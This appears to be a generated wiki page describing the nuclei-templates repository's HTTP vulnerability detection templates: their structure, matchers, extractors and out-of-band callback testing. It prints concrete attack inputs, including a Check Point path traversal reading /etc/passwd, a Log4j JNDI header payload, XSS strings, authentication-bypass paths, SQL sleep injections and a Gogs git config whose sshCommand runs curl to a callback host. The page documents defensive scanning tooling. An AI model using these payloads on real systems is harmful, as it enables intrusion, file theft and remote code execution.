- [http/cves/2020/CVE-2020-3452.yaml](http/cves/2020/CVE-2020-3452.yaml)
- [http/cves/2020/CVE-2020-5412.yaml](http/cves/2020/CVE-2020-5412.yaml)
- [http/cves/2020/CVE-2020-8193.yaml](http/cves/2020/CVE-2020-8193.yaml)
- [http/cves/2021/CVE-2021-1472.yaml](http/cves/2021/CVE-2021-1472.yaml)
- [http/cves/2021/CVE-2021-20038.yaml](http/cves/2021/CVE-2021-20038.yaml)
- [http/cves/2021/CVE-2021-21345.yaml](http/cves/2021/CVE-2021-21345.yaml)
- [http/cves/2021/CVE-2021-24215.yaml](http/cves/2021/CVE-2021-24215.yaml)
- [http/cves/2021/CVE-2021-24947.yaml](http/cves/2021/CVE-2021-24947.yaml)
- [http/cves/2021/CVE-2021-25003.yaml](http/cves/2021/CVE-2021-25003.yaml)
- [http/cves/2021/CVE-2021-30116.yaml](http/cves/2021/CVE-2021-30116.yaml)
- [http/cves/2021/CVE-2021-34621.yaml](http/cves/2021/CVE-2021-34621.yaml)
- [http/cves/2021/CVE-2021-36888.yaml](http/cves/2021/CVE-2021-36888.yaml)
- [http/cves/2021/CVE-2021-38540.yaml](http/cves/2021/CVE-2021-38540.yaml)
- [http/cves/2021/CVE-2021-39144.yaml](http/cves/2021/CVE-2021-39144.yaml)
- [http/cves/2021/CVE-2021-46419.yaml](http/cves/2021/CVE-2021-46419.yaml)
- [http/cves/2022/CVE-2022-0482.yaml](http/cves/2022/CVE-2022-0482.yaml)
- [http/cves/2022/CVE-2022-1329.yaml](http/cves/2022/CVE-2022-1329.yaml)
- [http/cves/2022/CVE-2022-23134.yaml](http/cves/2022/CVE-2022-23134.yaml)
- [http/cves/2022/CVE-2022-23544.yaml](http/cves/2022/CVE-2022-23544.yaml)
- [http/cves/2022/CVE-2022-23944.yaml](http/cves/2022/CVE-2022-23944.yaml)
- [http/cves/2022/CVE-2022-2461.yaml](http/cves/2022/CVE-2022-2461.yaml)
- [http/cves/2022/CVE-2022-24637.yaml](http/cves/2022/CVE-2022-24637.yaml)
- [http/cves/2022/CVE-2022-2633.yaml](http/cves/2022/CVE-2022-2633.yaml)
- [http/cves/2022/CVE-2022-28666.yaml](http/cves/2022/CVE-2022-28666.yaml)
- [http/cves/2022/CVE-2022-29013.yaml](http/cves/2022/CVE-2022-29013.yaml)
- [http/cves/2022/CVE-2022-29316.yaml](http/cves/2022/CVE-2022-29316.yaml)
- [http/cves/2022/CVE-2022-34267.yaml](http/cves/2022/CVE-2022-34267.yaml)
- [http/cves/2022/CVE-2022-36923.yaml](http/cves/2022/CVE-2022-36923.yaml)
- [http/cves/2022/CVE-2022-41412.yaml](http/cves/2022/CVE-2022-41412.yaml)
- [http/cves/2022/CVE-2022-46169.yaml](http/cves/2022/CVE-2022-46169.yaml)
- [http/cves/2022/CVE-2022-48323.yaml](http/cves/2022/CVE-2022-48323.yaml)
- [http/cves/2023/CVE-2023-22480.yaml](http/cves/2023/CVE-2023-22480.yaml)
- [http/cves/2023/CVE-2023-23897.yaml](http/cves/2023/CVE-2023-23897.yaml)
- [http/cves/2023/CVE-2023-27847.yaml](http/cves/2023/CVE-2023-27847.yaml)
- [http/cves/2023/CVE-2023-34124.yaml](http/cves/2023/CVE-2023-34124.yaml)
- [http/cves/2023/CVE-2023-3519.yaml](http/cves/2023/CVE-2023-3519.yaml)
- [http/cves/2023/CVE-2023-38952.yaml](http/cves/2023/CVE-2023-38952.yaml)
- [http/cves/2023/CVE-2023-39650.yaml](http/cves/2023/CVE-2023-39650.yaml)
- [http/cves/2023/CVE-2023-6655.yaml](http/cves/2023/CVE-2023-6655.yaml)
- [http/cves/2024/CVE-2024-13979.yaml](http/cves/2024/CVE-2024-13979.yaml)
- [http/cves/2024/CVE-2024-21136.yaml](http/cves/2024/CVE-2024-21136.yaml)
- [http/cves/2024/CVE-2024-21645.yaml](http/cves/2024/CVE-2024-21645.yaml)
- [http/cves/2024/CVE-2024-24919.yaml](http/cves/2024/CVE-2024-24919.yaml)
- [http/cves/2024/CVE-2024-32736.yaml](http/cves/2024/CVE-2024-32736.yaml)
- [http/cves/2024/CVE-2024-33939.yaml](http/cves/2024/CVE-2024-33939.yaml)
- [http/cves/2024/CVE-2024-35694.yaml](http/cves/2024/CVE-2024-35694.yaml)
- [http/cves/2024/CVE-2024-36104.yaml](http/cves/2024/CVE-2024-36104.yaml)
- [http/cves/2024/CVE-2024-36401.yaml](http/cves/2024/CVE-2024-36401.yaml)
- [http/cves/2024/CVE-2024-3656.yaml](http/cves/2024/CVE-2024-3656.yaml)
- [http/cves/2024/CVE-2024-36683.yaml](http/cves/2024/CVE-2024-36683.yaml)
- [http/cves/2024/CVE-2024-37843.yaml](http/cves/2024/CVE-2024-37843.yaml)
- [http/cves/2024/CVE-2024-38473.yaml](http/cves/2024/CVE-2024-38473.yaml)
- [http/cves/2024/CVE-2024-39646.yaml](http/cves/2024/CVE-2024-39646.yaml)
- [http/cves/2024/CVE-2024-44000.yaml](http/cves/2024/CVE-2024-44000.yaml)
- [http/cves/2024/CVE-2024-45216.yaml](http/cves/2024/CVE-2024-45216.yaml)
- [http/cves/2024/CVE-2024-47374.yaml](http/cves/2024/CVE-2024-47374.yaml)
- [http/cves/2024/CVE-2024-6922.yaml](http/cves/2024/CVE-2024-6922.yaml)
- [http/cves/2024/CVE-2024-7332.yaml](http/cves/2024/CVE-2024-7332.yaml)
- [http/cves/2024/CVE-2024-8698.yaml](http/cves/2024/CVE-2024-8698.yaml)
- [http/cves/2025/CVE-2025-11750.yaml](http/cves/2025/CVE-2025-11750.yaml)
- [http/cves/2025/CVE-2025-24813.yaml](http/cves/2025/CVE-2025-24813.yaml)
- [http/cves/2025/CVE-2025-30406.yaml](http/cves/2025/CVE-2025-30406.yaml)
- [http/cves/2025/CVE-2025-31161.yaml](http/cves/2025/CVE-2025-31161.yaml)
- [http/cves/2025/CVE-2025-31324.yaml](http/cves/2025/CVE-2025-31324.yaml)
- [http/cves/2025/CVE-2025-3248.yaml](http/cves/2025/CVE-2025-3248.yaml)
- [http/cves/2025/CVE-2025-34038.yaml](http/cves/2025/CVE-2025-34038.yaml)
- [http/cves/2025/CVE-2025-53770.yaml](http/cves/2025/CVE-2025-53770.yaml)
- [http/cves/2025/CVE-2025-53771.yaml](http/cves/2025/CVE-2025-53771.yaml)
- [http/default-logins/3ware-default-login.yaml](http/default-logins/3ware-default-login.yaml)
- [http/default-logins/apache/apache-streampark-default-login.yaml](http/default-logins/apache/apache-streampark-default-login.yaml)
- [http/default-logins/unify/unify-hipath-default-login.yaml](http/default-logins/unify/unify-hipath-default-login.yaml)
- [http/exposed-panels/freescout-panel.yaml](http/exposed-panels/freescout-panel.yaml)
- [http/exposed-panels/juniper-panel.yaml](http/exposed-panels/juniper-panel.yaml)
- [http/misconfiguration/eslint-ignore-exposure.yaml](http/misconfiguration/eslint-ignore-exposure.yaml)
- [http/technologies/apache/apache-streampark-detect.yaml](http/technologies/apache/apache-streampark-detect.yaml)
- [http/vulnerabilities/backdoor/sap-netweaver-backdoor.yaml](http/vulnerabilities/backdoor/sap-netweaver-backdoor.yaml)
- [network/cves/2025/CVE-2025-47188.yaml](network/cves/2025/CVE-2025-47188.yaml)

</details>



## Purpose and Scope

This document details the HTTP/Web application vulnerability templates maintained in the nuclei-templates repository. These templates focus on common and critical web security flaws such as Remote Code Execution (RCE), SQL Injection, Cross-Site Scripting (XSS), authentication bypass, path traversal, and deserialization attacks. The `http/` directory alone includes **9,205 HTTP templates**, accounting for 93% of all templates in the repository, reflecting the heavy prevalence of web-based vulnerabilities.

For CVE metadata and template organization, see [CVE Database Structure (3.1)](). For administrative panel exposures and default credentials, see [Exposed Panels and Misconfigurations (3.3)](). For CMS-specific weaknesses like WordPress and Joomla, see [CMS-Specific Vulnerabilities (3.4)]().

---

## Vulnerability Categories

HTTP vulnerability templates span several core categories:

| Category             | Description                                  | Example CVEs and Tags                          |
|----------------------|----------------------------------------------|-----------------------------------------------|
| Remote Code Execution (RCE) | Arbitrary code execution on target systems     | CVE-2021-44228 (Log4j), CVE-2023-0297 (PyLoad), CVE-2022-36553 (Hytec Router) |
| SQL Injection (SQLi) | Injection of malicious SQL queries              | CVE-2024-8503 (VICIdial), CVE-2024-1071 (Ultimate Member plugin) |
| Cross-Site Scripting (XSS) | Injection of malicious browser scripts          | CVE-2023-6275 (TOTVS Fluig), CVE-2021-42063 (SAP Knowledge Warehouse) |
| Authentication Bypass | Circumvention of authentication controls      | CVE-2024-0204 (GoAnywhere), CVE-2024-1709 (ScreenConnect) |
| Path Traversal / Local File Inclusion (LFI) | Access or read files outside authorized directories | CVE-2024-24919 (Check Point), CVE-2020-12832 (WordPress Simple File List) |
| Server-Side Request Forgery (SSRF) | Server-initiated arbitrary URL access          | CVE-2023-43654 (TorchServe)                    |
| Information Disclosure | Exposure of sensitive or internal data        | CVE-2024-21644 (PyLoad Config), CVE-2021-38314 (WordPress Redux) |
| Access Control        | Insufficient enforcement of permissions        | CVE-2024-21644, CVE-2020-27866 (NETGEAR)      |
| Command Injection     | OS command execution via web interface          | CVE-2022-36553 (Hytec Router)                  |
| Deserialization       | Unsafe deserialization leading to exploitation | CVE-2023-0669 (GoAnywhere), CVE-2022-24637 (OWA) |

```mermaid
graph TB
    HTTP["http/ Directory\n(9,205 Templates)"]
    
    subgraph "Vulnerability Categories"
        RCE["Remote Code Execution\nCVE-2021-44228\nCVE-2023-0297\nCVE-2022-36553"]
        SQLI["SQL Injection\nCVE-2024-8503\nCVE-2024-1071"]
        XSS["Cross-Site Scripting\nCVE-2023-6275\nCVE-2021-42063"]
        AUTHBYPASS["Authentication Bypass\nCVE-2024-0204\nCVE-2024-1709"]
        LFI["Path Traversal / LFI\nCVE-2024-24919\nCVE-2020-12832"]
        SSRF["SSRF\nCVE-2023-43654"]
        INFODISC["Information Disclosure\nCVE-2024-21644\nCVE-2021-38314"]
    end
    
    subgraph "Detection Techniques"
        OAST["OAST: Out-of-Band Testing\ninteractsh callbacks"]
        REGEX["Regex Matching\nresponse bodies and headers"]
        TIMEBASED["Time-Based Checks\nSLEEP() in SQLi"]
        STATUS["Status Code Checks\n200, 302, 404"]
    end
    
    HTTP --> RCE & SQLI & XSS & AUTHBYPASS & LFI & SSRF & INFODISC
    
    RCE --> OAST
    RCE --> REGEX
    SQLI --> TIMEBASED & REGEX
    XSS --> REGEX
    AUTHBYPASS --> STATUS & REGEX
    LFI --> REGEX
    SSRF --> OAST
    INFODISC --> REGEX
```

**Diagram 1: HTTP Vulnerability Taxonomy and Primary Detection Techniques**

Sources:  
[http/cves/2024/CVE-2024-24919.yaml:3-59](), [http/cves/2023/CVE-2023-6275.yaml:4-52](), [http/cves/2021/CVE-2021-44228.yaml:29-82](), [http/cves/2024/CVE-2024-0204.yaml:3-56](), [http/cves/2024/CVE-2024-1709.yaml:3-63](), [http/cves/2023/CVE-2023-43654.yaml:3-51]()

---

## Template Structure Overview

### Information Block (`info`)

Each vulnerability template starts with an `info` section describing metadata:

```yaml
info:
  name: "Vulnerable Product and Issue"
  author: "author_list"
  severity: critical | high | medium | low | info
  description: |
    Detailed description of the vulnerability and effects.
  classification:
    cvss-metrics: "CVSS Vector String"
    cvss-score: 9.8
    cve-id: CVE-YYYY-NNNNN
    cwe-id: CWE-XX
    epss-score: 0.xxxxx
    epss-percentile: 0.xxxxx
  metadata:
    verified: true | false
    max-request: integer (max HTTP requests expected)
    vendor: "vendor_name"
    product: "product_name"
  tags: cve,cve2024,rce,sqli,xss,lfi,auth-bypass,kev,vkev,vuln
```

This block sets context for severity, impact, CVSS scoring, and reference tags for filtering.

### HTTP Request Definition

Templates specify HTTP requests either in `path` shorthand or fully raw HTTP format.

**Example Raw HTTP Request:**

```yaml
http:
  - raw:
      - |
        POST /clients/MyCRL HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip

        aCSHELL/../../../../../../../etc/passwd
```

Variable templating like `{{Hostname}}` and `{{interactsh-url}}` enable dynamic targeting and callback detection.

### Matchers and Extractors

Matchers assert vulnerability conditions based on the response:

```yaml
matchers:
  - type: regex | word | status | dsl
    part: body | header | interactsh_protocol | interactsh_request
    words: ["string1", "string2"]         # for type: word
    regex: ["pattern1", "pattern2"]       # for regex matching
    status: [200, 302]                    # for status code filtering
    condition: and | or
matchers-condition: and | or  # combine multiple matchers
```

Extractors capture values from responses for use in chained requests:

```yaml
extractors:
  - type: regex | json | kval
    part: body | header
    name: extractor_name
    group: 1
    regex: ['pattern with (groups)']
    internal: true  # hidden from output, used as variables
```

Sources: [http/cves/2024/CVE-2024-24919.yaml:3-59](), [http/cves/2023/CVE-2023-6275.yaml:10-50]()

---

## Remote Code Execution (RCE) Templates

### Log4j JNDI Remote Code Execution (CVE-2021-44228)

This template exploits the Log4j 2.x JNDI lookup vulnerability by injecting LDAP-based payloads into multiple HTTP headers. It leverages the Interactsh out-of-band service to detect DNS callbacks confirming code execution.

**Key Features:**

- Injects JNDI payloads into 17 different headers including `User-Agent`, `Referer`, and `X-Forwarded-For`.
- Uses randomized variables in the payload `${:-{{rand1}}}${:-{{rand2}}}` to evade WAFs.
- Matching is based on DNS callback logs from Interactsh and regex patterns on interaction requests.

```mermaid
graph LR
    REQ["HTTP Request with JNDI Payloads"]
    HEADERS["Injection Into HTTP Headers\nUser-Agent, Referer, Cookie, ..."]
    PAYLOAD["${jndi:ldap://${:-rand1}${:-rand2}.${hostName}.${interactsh-url}}"]
    INTERACTSH["Interactsh Server\nReceives DNS/HTTP Callbacks"]
    MATCH["Matchers\nDNS Interaction & Regex"]
    CONFIRM["Vulnerability Confirmed"]

    REQ --> HEADERS --> PAYLOAD --> INTERACTSH --> MATCH --> CONFIRM
```

Sources: [http/cves/2021/CVE-2021-44228.yaml:29-82]()

### PyLoad js2py Code Injection RCE (CVE-2023-0297)

Detects code injection through PyLoad's vulnerable `/flash/addcrypted2` endpoint by injecting Python code that triggers a callback to Interactsh.

Flow:

1. Initial GET request to verify PyLoad presence.
2. POST with injected Python code in the `jk` parameter executing `os.system()` call.
3. Verification via Interactsh callback confirms RCE.

Sources: [http/cves/2023/CVE-2023-0297.yaml:39-71]()

### Command Injection: Hytec Router (CVE-2022-36553)

This template confirms OS command injection by sending commands to `popen.cgi` and analyzing output:

- Linux commands like `cat /etc/passwd`, detected by regex for `root:.*:0:0:`.
- Windows commands like `type C://Windows/win.ini`, identified by matching typical `win.ini` sections.

Uses DSL matchers combining regex and status codes.

Sources: [http/cves/2022/CVE-2022-36553.yaml:30-67]()

---

## SQL Injection (SQLi) Templates

### Time-Based SQL Injection Technique

Time-based SQLi templates inject payloads causing deliberate response delays (SLEEP, WAITFOR DELAY, pg_sleep) to detect vulnerability without direct output changes.

```mermaid
graph TB
    TEMPLATE["Template"]
    REQ["HTTPRequest w/ SQLi"]
    PAYLOAD["Payload with SLEEP(N)"]
    SLEEP["DB Delays Response"]
    TIMER["Measure Response Time"]
    MATCH["DSL Matcher: duration_1>=N && status_code==200"]

    TEMPLATE --> REQ --> PAYLOAD --> SLEEP --> TIMER --> MATCH
```

Sources: [http/cves/2024/CVE-2024-8503.yaml:30-58]()

### VICIdial SQL Injection (CVE-2024-8503)

Two-step detection:

1. Identify the system via GET `/vicidial/welcome.php` with content checks.
2. Exploit a SQL time delay via an authorization header in another GET request:
   - The payload injects `sleep(6)` to slow response.
   - Matcher checks for duration >= 6 seconds.

Sources: [http/cves/2024/CVE-2024-8503.yaml:29-58]()

### WordPress Ultimate Member SQL Injection (CVE-2024-1071)

This template extracts a nonce required for POSTing SQLi payload in the `sorting` parameter and measures delayed response time for detection.

Sequence:

- Extract nonce from homepage content.
- POST malicious payload exploiting SQLi to cause 5-second delay.
- Matcher confirms if delay and response conditions meet.

Sources: [http/cves/2024/CVE-2024-1071.yaml:34-66]()

---

## Cross-Site Scripting (XSS) Templates

### TOTVS Fluig Reflected XSS (CVE-2023-6275)

Tests parameters `redirectUrl` and `user` for reflected XSS with injected payload `"><script>alert(document.domain)</script>`.

Matchers assert presence of the exact script in the response body, HTTP 200 status, and correct content-type.

Sources: [http/cves/2023/CVE-2023-6275.yaml:29-52]()

### SAP KW XSS Using HTML Entities (CVE-2021-42063)

Payload uses decimal and hex HTML entities to evade input filters. The URL path includes:

```
/SAPIrExtHelp/random/SAPIrExtHelp/random/"><SVG ONLOAD=&#97&#108&#101&#114&#116(&#x64&#x6f&#x63&#x75&#x6d&#x65&#x6e&#x74&#x2e&#x64&#x6f&#x6d&#x61&#x69&#x6e)>.asp
```

Sources: [http/cves/2021/CVE-2021-42063.yaml:36-57]()

---

## Authentication Bypass Vulnerabilities

### Pattern: Path/Alternate Path Traversal

Bypass leveraging improper path normalization using sequences like `..;/` or crafted URLs to reach admin/setup pages without auth.

```mermaid
graph TB
    PATHTRAVERSE["Path Traversal\n../ or ..;/"]
    ALT_PATH["Alternate Path Access\n/SetupWizard.aspx/random"]
    DEBUG_ENDPOINT["Debug Endpoint Access\n/setup.cgi?todo=debug"]

    GA["GoAnywhere MFT CVE-2024-0204\nGET /goanywhere/images/..;/wizard/InitialAccountSetup.xhtml"]
    SC["ScreenConnect CVE-2024-1709\nGET /SetupWizard.aspx/{{rand_text_alpha(10)}}"]
    NG["NETGEAR CVE-2020-27866\nGET /setup.cgi?todo=debug&x=currentsetting.htm"]

    PATHTRAVERSE --> GA
    ALT_PATH --> SC
    DEBUG_ENDPOINT --> NG
```

Sources: [http/cves/2024/CVE-2024-0204.yaml:39-56](), [http/cves/2024/CVE-2024-1709.yaml:38-63]()

### GoAnywhere MFT Authentication Bypass (CVE-2024-0204)

Exploits path manipulation on `/goanywhere/images/..;/wizard/InitialAccountSetup.xhtml` to access admin setup with no authentication.

Sources: [http/cves/2024/CVE-2024-0204.yaml:39-56]()

### ConnectWise ScreenConnect Bypass (CVE-2024-1709)

Accesses `/SetupWizard.aspx/{{rand_text_alpha(10)}}` with dynamic random strings to bypass authentication and access setup pages.

Sources: [http/cves/2024/CVE-2024-1709.yaml:38-63]()

---

## Local File Inclusion and Path Traversal

### Check Point Quantum Gateway LFI (CVE-2024-24919)

Reads `/etc/passwd` by exploiting an LFI through POST `/clients/MyCRL` with payload:

```
aCSHELL/../../../../../../../etc/passwd
```

Matchers require the presence of `"root:.*"` and `"nobody:.*"` in the response body along with HTTP 200 status.

Sources: [http/cves/2024/CVE-2024-24919.yaml:38-59]()

### WordPress Simple File List Path Traversal (CVE-2020-12832)

Allows upload of files outside intended directories leading to remote file overwrite and arbitrary file reads.

Uses multipart form file uploads with directory traversal in `eeSFL_FileUploadDir` parameter.

Detection via subsequent GET request verifies file presence.

Sources: [http/cves/2020/CVE-2020-12832.yaml:33-113]()

### Apache OFBiz Directory Traversal & Remote Code Execution (CVE-2024-36104)

Exploits improper limitation on pathname to execute groovy code via directory traversal in POST requests to `/webtools/control/forgotPassword/%2e/%2e/ProgramExport`.

Matchers include regex for IP addresses, error traces, and HTTP 200 status.

Sources: [http/cves/2024/CVE-2024-36104.yaml:43-76]()

---

## Server-Side Request Forgery (SSRF)

### PyTorch TorchServe SSRF (CVE-2023-43654)

Triggers SSRF by POSTing:

```
POST /models?url=http%3a//{{interactsh-url}}
```

Detection uses interactsh protocol word matcher and response Content-Type JSON with User-Agent header indicating Java client call-back.

Sources: [http/cves/2023/CVE-2023-43654.yaml:29-51]()

### DNS Rebinding Detection

dns-rebinding.yaml template detects DNS responses resolving to private IPs or IPv6 ULAs indicating potential DNS rebinding vulnerabilities.

Regex matchers check for typical RFC1918 IPv4 private ranges and `fd00::/8` IPv6 ranges.

Sources: [dns/dns-rebinding.yaml:16-49]()

---

## Information Disclosure Vulnerabilities

### PyLoad Configuration Exposure (CVE-2024-21644)

Accesses `/render/info.html` endpoint revealing Flask internal configuration including `SECRET_KEY` and session variables in HTML-encoded output.

Matchers confirm the presence of encoded `SECRET_KEY` and session tokens in the response.

Sources: [http/cves/2024/CVE-2024-21644.yaml:45-61]()

### WordPress Redux Framework Info Disclosure (CVE-2021-38314)

Dynamically generates AJAX request parameter `action` as:

```
md5({{Hostname}}/-redux)
```

The endpoint leaks active plugin details, PHP version, and hashed keys.

Uses DSL matchers to confirm informative response presence.

Sources: [http/cves/2021/CVE-2021-38314.yaml:33-66]()

---

## OAST (Out-of-Band Application Security Testing) Integration

Many RCE, SSRF, and deserialization templates rely on external callback mechanisms using Interactsh.

Key components:

- Injection of payloads referencing `${interactsh-url}`, a unique domain controlled by the tester.
- Validation via matchers checking Interactsh interaction protocol (DNS, HTTP, SMTP).
- Extractors pull hostname and interaction details from callbacks.

```mermaid
graph TB
    TEMPLATE["Template with {{interactsh-url}} Payload"]
    
    subgraph InjectionTypes
        JNDI["JNDI Injection"]
        CMD["Command Injection"]
        SSRF["SSRF"]
        DESER["Deserialization"]
    end
    
    INTERACTSH["Interactsh Server\n(DNS/HTTP/SMTP)"]
    
    subgraph ProtocolMatchers
      DNS["interactsh_protocol: dns"]
      HTTP["interactsh_protocol: http"]
      SMTP["interactsh_protocol: smtp"]
    end
    
    subgraph RequestMatchers
      UA["interactsh_request User-Agent check"]
      HOST["Hostname extraction"]
    end

    TEMPLATE --> JNDI & CMD & SSRF & DESER
    JNDI & CMD & SSRF & DESER --> INTERACTSH
    INTERACTSH --> DNS & HTTP & SMTP
    INTERACTSH --> UA & HOST
```

Sources: [http/cves/2021/CVE-2021-44228.yaml:60-82](), [http/cves/2023/CVE-2023-43654.yaml:36-51](), [http/cves/2023/CVE-2023-0297.yaml:61-71]()

---

## Advanced Detection Patterns

### Multi-Stage Flows and JavaScript Extraction

Some templates execute multiple HTTP requests with sophisticated logic including JavaScript extraction:

**Open Web Analytics RCE Flow:**

```yaml
flow: |
  http(1);  # Trigger cache with failed login
  http(2);  # Retrieve cached serialized object
  javascript();  # Extract password hash
  http(3);  # Change password authenticated
  http(4);  # Log in with new password
  http(5); http(6); http(7);  # Execute further RCE chain
```

JavaScript snippet to parse PHP serialized data:

```javascript
idx=serobj.indexOf('temp_passkey');
passubstr=serobj.substring(idx,idx+120);
temp_pass=(passubstr.match(/s:32:"([a-f0-9]{32})"/)[1]);
```

Sources: [http/cves/2022/CVE-2022-24637.yaml:36-166]()

### Authenticated Intrusive Actions

Some templates, tagged `intrusive` and `authenticated`, perform state-changing actions to verify exploitability:

**Gogs RCE (CVE-2022-0415):**
- Logs into Gogs
- Creates a dummy repository
- Uploads `.git/config` with malicious git sshCommand running curl to Interactsh
- Runs git fetch to trigger command execution

`.git/config` payload snippet:

```
[core]
    sshCommand = curl http://{{interactsh-url}} -I
```

Sources: [http/cves/2022/CVE-2022-0415.yaml:39-125]()

---

## Matcher Type Reference

| Matcher Type | Applicable Part          | Functionality                          | Example Usage                                      |
|--------------|-------------------------|-------------------------------------|---------------------------------------------------|
| `word`       | `body`, `header`         | Checks response contains words      | `words: ["login", "error"]`                        |
| `regex`      | `body`, `header`, `interactsh_request` | Regex pattern match                   | `regex: ["root:.*:0:0:"]`                          |
| `status`     | N/A                     | HTTP status code matching            | `status: [200, 302]`                               |
| `dsl`        | N/A                     | Complex boolean expressions          | `dsl: ["duration>=6", "contains(body, 'vulnerable')"]` |

### Useful DSL Functions

- `contains(string, substring)`
- `regex(pattern, string)`
- `len(string)`
- `contains_all(string, substr1, substr2, ...)`
- `duration` (seconds of response time)
- `status_code`
- `content_type`

Sources: [http/cves/2024/CVE-2024-8503.yaml:37-58](), [http/cves/2021/CVE-2021-38314.yaml:46-60]()

---

## Extractor Types and Usage

- **Regex Extractor with Group**

```yaml
extractors:
  - type: regex
    part: body
    name: nonce
    group: 1
    regex:
      - 'name="owa_nonce" value="([a-z0-9]+)"'
    internal: true
```

Extracted values are stored internally and can be referenced in subsequent requests via `{{nonce}}`.

- **Kval (Key-Value) Extractor**

Extracts header values like `Server` for reporting or further matching.

Sources: [http/cves/2022/CVE-2022-24637.yaml:128-135](), [http/cves/2024/CVE-2024-1709.yaml:59-63]()

---

## Tag-Based Template Categorization

Templates use standardized tags for filtering, reporting, and prioritization:

| Tag Category         | Examples                                       | Purpose                                    |
|----------------------|------------------------------------------------|--------------------------------------------|
| CVE Year             | `cve2020`, `cve2021`, `cve2023`, `cve2024`     | Organize templates by CVE publication year |
| Vulnerability Type   | `rce`, `sqli`, `xss`, `lfi`, `ssrf`, `auth-bypass` | Specify vulnerability category              |
| Severity Indicator   | `kev`, `vkev`                                    | Mark CISA KEV vulnerabilities needing immediate attention |
| Detection Method    | `oast`, `time-based-sqli`                        | Identify test technique                      |
| Target Technology    | `wordpress`, `php`, `java`                       | Platform or framework targeting             |
| State Modification  | `intrusive`, `authenticated`                      | Indicates risk level and requirement        |

The KEV and VKEV tags denote vulnerabilities listed in the CISA Known Exploited Vulnerabilities catalog, emphasizing urgency for remediation.

Sources: [http/cves/2021/CVE-2021-44228.yaml:29](), [http/cves/2024/CVE-2024-1071.yaml:33](), [http/cves/2022/CVE-2022-0415.yaml:36]()

---

# Summary

The nuclei-templates repository provides a comprehensive and well-structured community-driven collection of HTTP/web application vulnerability detection templates. Leveraging flexible HTTP request definitions, powerful matcher DSLs, extractors, and Out-of-Band callback mechanisms via Interactsh, it covers the full spectrum of critical web vulnerabilities, enabling automated and accurate security scanning for a wide range of targets.

---

**Primary Sources:**  
All HTTP CVE templates in [http/cves/]() directory, e.g. [http/cves/2024/CVE-2024-24919.yaml](), [http/cves/2024/CVE-2024-8503.yaml](), [http/cves/2021/CVE-2021-44228.yaml]()  
Vulnerability classification in [TEMPLATES-STATS.md]()  
CVE metadata in [cves.json]()

---

# Page: Exposed Panels and Misconfigurations

# Exposed Panels and Misconfigurations

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [code/cves/2024/CVE-2024-4340.yaml](code/cves/2024/CVE-2024-4340.yaml)
- [http/cnvd/2023/CNVD-C-2023-76801.yaml](http/cnvd/2023/CNVD-C-2023-76801.yaml)
- [http/cves/2014/CVE-2014-6271.yaml](http/cves/2014/CVE-2014-6271.yaml)
- [http/cves/2022/CVE-2022-0342.yaml](http/cves/2022/CVE-2022-0342.yaml)
- [http/cves/2022/CVE-2022-48197.yaml](http/cves/2022/CVE-2022-48197.yaml)
- [http/cves/2023/CVE-2023-39007.yaml](http/cves/2023/CVE-2023-39007.yaml)
- [http/cves/2023/CVE-2023-40504.yaml](http/cves/2023/CVE-2023-40504.yaml)
- [http/cves/2023/CVE-2023-51409.yaml](http/cves/2023/CVE-2023-51409.yaml)
- [http/cves/2024/CVE-2024-44849.yaml](http/cves/2024/CVE-2024-44849.yaml)
- [http/cves/2024/CVE-2024-4879.yaml](http/cves/2024/CVE-2024-4879.yaml)
- [http/cves/2024/CVE-2024-5217.yaml](http/cves/2024/CVE-2024-5217.yaml)
- [http/cves/2024/CVE-2024-7854.yaml](http/cves/2024/CVE-2024-7854.yaml)
- [http/cves/2024/CVE-2024-8181.yaml](http/cves/2024/CVE-2024-8181.yaml)
- [http/cves/2024/CVE-2024-8517.yaml](http/cves/2024/CVE-2024-8517.yaml)
- [http/cves/2025/CVE-2025-26319.yaml](http/cves/2025/CVE-2025-26319.yaml)
- [http/cves/2025/CVE-2025-58434.yaml](http/cves/2025/CVE-2025-58434.yaml)
- [http/default-logins/ibm/ibm-mfp-default-login.yaml](http/default-logins/ibm/ibm-mfp-default-login.yaml)
- [http/exposed-panels/authentik-panel.yaml](http/exposed-panels/authentik-panel.yaml)
- [http/exposed-panels/deep-sea-electronics-dse855-detect.yaml](http/exposed-panels/deep-sea-electronics-dse855-detect.yaml)
- [http/exposed-panels/digi-router-panel.yaml](http/exposed-panels/digi-router-panel.yaml)
- [http/exposed-panels/easyjob-panel.yaml](http/exposed-panels/easyjob-panel.yaml)
- [http/exposed-panels/fronius-inverter-panel.yaml](http/exposed-panels/fronius-inverter-panel.yaml)
- [http/exposed-panels/janitza-gridvis-detect.yaml](http/exposed-panels/janitza-gridvis-detect.yaml)
- [http/exposed-panels/janitza-umg-panel.yaml](http/exposed-panels/janitza-umg-panel.yaml)
- [http/exposed-panels/kaco-new-energy-detect.yaml](http/exposed-panels/kaco-new-energy-detect.yaml)
- [http/exposed-panels/kemp-loadmaster-panel.yaml](http/exposed-panels/kemp-loadmaster-panel.yaml)
- [http/exposed-panels/loxone-web-panel.yaml](http/exposed-panels/loxone-web-panel.yaml)
- [http/exposed-panels/m-bus-panel.yaml](http/exposed-panels/m-bus-panel.yaml)
- [http/exposed-panels/macos-server-panel.yaml](http/exposed-panels/macos-server-panel.yaml)
- [http/exposed-panels/morningstar-prostar-mppt-detect.yaml](http/exposed-panels/morningstar-prostar-mppt-detect.yaml)
- [http/exposed-panels/mpftvc-admin-panel.yaml](http/exposed-panels/mpftvc-admin-panel.yaml)
- [http/exposed-panels/openam-panel.yaml](http/exposed-panels/openam-panel.yaml)
- [http/exposed-panels/osisoft-pi-vision-panel.yaml](http/exposed-panels/osisoft-pi-vision-panel.yaml)
- [http/exposed-panels/outback-power-detect.yaml](http/exposed-panels/outback-power-detect.yaml)
- [http/exposed-panels/phpmyadmin-panel.yaml](http/exposed-panels/phpmyadmin-panel.yaml)
- [http/exposed-panels/raritan-pdu-panel.yaml](http/exposed-panels/raritan-pdu-panel.yaml)
- [http/exposed-panels/redlion-hmi-panel.yaml](http/exposed-panels/redlion-hmi-panel.yaml)
- [http/exposed-panels/sel-rtac-panel.yaml](http/exposed-panels/sel-rtac-panel.yaml)
- [http/exposed-panels/solar-log-panel.yaml](http/exposed-panels/solar-log-panel.yaml)
- [http/exposed-panels/webeditors-check-detect.yaml](http/exposed-panels/webeditors-check-detect.yaml)
- [http/exposed-panels/westermo-router-panel.yaml](http/exposed-panels/westermo-router-panel.yaml)
